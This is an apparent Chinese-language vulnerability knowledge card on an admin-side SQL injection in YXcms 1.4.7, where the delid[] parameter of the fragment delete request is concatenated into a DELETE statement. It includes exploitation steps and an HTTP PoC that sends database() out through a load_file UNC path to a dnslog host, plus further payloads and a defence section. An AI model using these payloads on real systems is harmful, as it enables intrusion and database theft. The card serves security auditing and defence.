---
id: web-generic-sqli-yxcms-fragment-delid-in-string-where-dnslog
title: YXcms 碎片删除 delid[] 经 implode 拼进 id in (...) 字符串 WHERE：后台 DELETE 语句注入，load_file UNC 路径 DNSLOG 外带
type: scenario
domain: web
path: web/generic/sqli
technique: yxcms-fragment-delid-implode-string-where-injection
aliases:
- YXcms SQL 注入
- YXcms fragment delid 注入
- id in 字符串拼接注入
- implode delid 注入
- load_file UNC DNSLOG
- 后台 DELETE 注入
tags:
- php
- sqli
- cms
- yxcms
- second-order
- string-concatenation
- delete-injection
- dnslog
- oob
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T01:38:52+08:00'
  notes: 已对照原文与16张图核对：fragmentController::del 的 implode(',',['delid']) 拼 id in () 与 cpModel/cpMysql parseCondition 字符串 where 直拼一致；图14 请求 delid[]=select load_file(concat('\\',(select database()),'.test.dnslog.link\abc')) 与卡内 PoC 逐字符一致，图15 DNSLOG 收到 yxcms.test.dnslog.link 证明 database()=yxcms，外带链打通；原文『较鸡肋』评价已如实保留。未验证点：未本地复现；frontmatter 无 sources/source_url。
---

## 一句话结论

YXcms 后台碎片管理的批量删除接口 `POST /index.php?r=admin/fragment/del` 把数组参数 `delid[]` 直接 `implode(',', ...)` 拼成 `id in (<delid>)` 字符串交给模型 `delete()`；模型层 `parseCondition()` 对字符串 `where` 不做转义、直接拼进 `DELETE FROM <table> WHERE ...`，攻击者在 `delid[]` 中放入子查询即可执行任意 SQL。由于删除语句没有查询回显，可用 MySQL `load_file()` 的 Windows UNC 路径触发 DNS 请求，把 `database()` 等数据外带到 DNSLOG（文章实测收到 `yxcms.<dnslog 域>` 解析记录）。

## 原理

- **入口拼接**：`protected/apps/admin/controller/fragmentController.php` 的 `del()` 在 POST 分支执行 `$delid=implode(',',$_POST['delid']); model('fragment')->delete('id in ('.$delid.')');`。`delid[]` 的元素可为任意字符串，`implode` 只加逗号不转义，最终条件字符串形如 `id in (2,<攻击者内容>)`。
- **字符串 where 直拼**：`model::delete($condition)` 调 `->where($condition)->delete()`；`cpModel::delete()` 取 `_parseCondition()` 生成 `$where`，拼成 `DELETE FROM $table $where` 后 `execute()`。`cpMysql::parseCondition($options)` 的分支是：`is_string($options['where'])` 时 `$condition .= $options['where'];`——**字符串条件原样拼接**；只有数组条件才逐个 `escape()`（`mysql_real_escape_string`）。因此 `id in (...)` 内部完全由攻击者控制。
- **为什么能外带**：DELETE 语句不返回查询结果，属于盲注；MySQL 在 Windows 上解析 `load_file('\\\\host\\share')` 形式的 UNC 路径时会向 `host` 发起 SMB/DNS 解析请求，把子查询结果拼进主机名即可通过 DNSLOG 观察。Linux 下 `load_file` 不支持 UNC，可改用其它 OOB 手法或布尔/时间盲注。
- **为什么成立**：安全边界在「数组条件 vs 字符串条件」的双形态；应用把用户输入先格式化成字符串条件，绕过了框架的数组转义路径，等价于把参数化查询退化成字符串拼接。

## 触发条件

- 攻击者已登录 YXcms 后台（`admin/fragment` 为后台功能；文章环境 YxcmsApp 1.4.7）；
- 目标数据库为 MySQL，Windows 平台或可发起 UNC 解析（文章在 Windows + PHP 5.6.9 环境实测 DNSLOG 收到请求）；
- Web 进程/数据库账号有 `LOAD_FILE` 权限且 `secure_file_priv` 允许（默认空；Windows UNC 读取受权限影响，但 DNS 解析在尝试阶段即发生）；
- 目标出网 DNS 可用（否则需换其它盲注通道）。

## 利用步骤

1. 登录后台，打开「碎片信息」列表（`/index.php?r=admin/fragment/index`），勾选任意记录点删除并抓包。
2. 请求为 `POST /index.php?r=admin/fragment/del`，参数含 `delid[]` 与 `_hash`（框架表单 token，保持原值）。
3. 把 `delid[]` 改成一个 SQL 子查询表达式，例如 `select load_file(concat('\\\\',(select database()),'.<你的 dnslog 域>\\abc'))`；最终 SQL 为 `DELETE FROM <table> WHERE id in (select load_file(concat('\\\\',(select database()),'.<域>\\abc')))`。
4. 观察 DNSLOG 平台：文章收到 `yxcms.test.dnslog.link` 解析，证明 `database()` 回显为 `yxcms`；把子查询换成 `select group_concat(table_name) from information_schema.tables where table_schema=database()` 等即可继续外带（注意主机名长度/非法字符限制，可分段 hex 或 substr）。
5. 也可直接注入布尔/时间条件（如 `id in (1) and sleep(5)`）做盲注，但文章确认 DNS 外带可用。

## PoC

```http
POST /YXCMS_v1.4.7/index.php?r=admin/fragment/del HTTP/1.1
Host: 127.0.0.1
Cookie: <后台会话>
Content-Type: application/x-www-form-urlencoded
Content-Length: 192

delid%5B%5D=select load_file(concat('\\\\',(select database()),'.test.dnslog.link\\abc'))&_hash=<页面 token>
```

对应 SQL：

```sql
DELETE FROM <fragment 表> WHERE id in (select load_file(concat('\\\\',(select database()),'.test.dnslog.link\\abc')))
```

DNSLOG 收到 `<database 值>.test.dnslog.link` 即注入成功（文章截图记录为 `yxcms.test.dnslog.link`）。

## 变体与关联

- **同类「数组 → 字符串 where」退化**：任何把用户数组 `implode` 后当字符串条件传入模型 `where()` 的写法都绕过框架的数组转义；ThinkPHP 3.2 的 `where` 字符串直拼、Yii `createCommand` 拼接同理。
- **OOB 外带通用手法**：MySQL Windows UNC `load_file` 触发 DNS/SMB 的机制与 [[web-generic-sqli-dnslog-oob-exfiltration]] 同类；Java 侧可用 `detectCustomCollations` 等 JDBC 特性达成类似效果。
- **与 YXcms 其它漏洞组合**：后台已有模板文件写入 getshell（[[web-php-rce-yxcms-default-admin-template-file-webshell]]），SQL 注入可用于读取管理员哈希/配置等。

## 检测与防御

- 模型层禁止字符串 `where` 直拼：`where()` 只接受数组/参数化条件，字符串条件必须走 `whereRaw` 且使用绑定参数；审计所有 `implode` 后直接传入 `where`/`delete` 的调用。
- 数据库账号最小权限，关闭 `FILE` 权限（`load_file` 依赖），设置 `secure_file_priv`。
- 出站限制：Web/数据库服务器不应能向任意外部主机发起 DNS/SMB 解析；监控异常 UNC 路径与 DNS 查询。
- 日志检测 `id in (` 后出现 `select`/`load_file`/`sleep` 等关键字的请求；后台批量删除接口加 CSRF token 与参数类型校验（如 `delid` 必须是整数数组）。
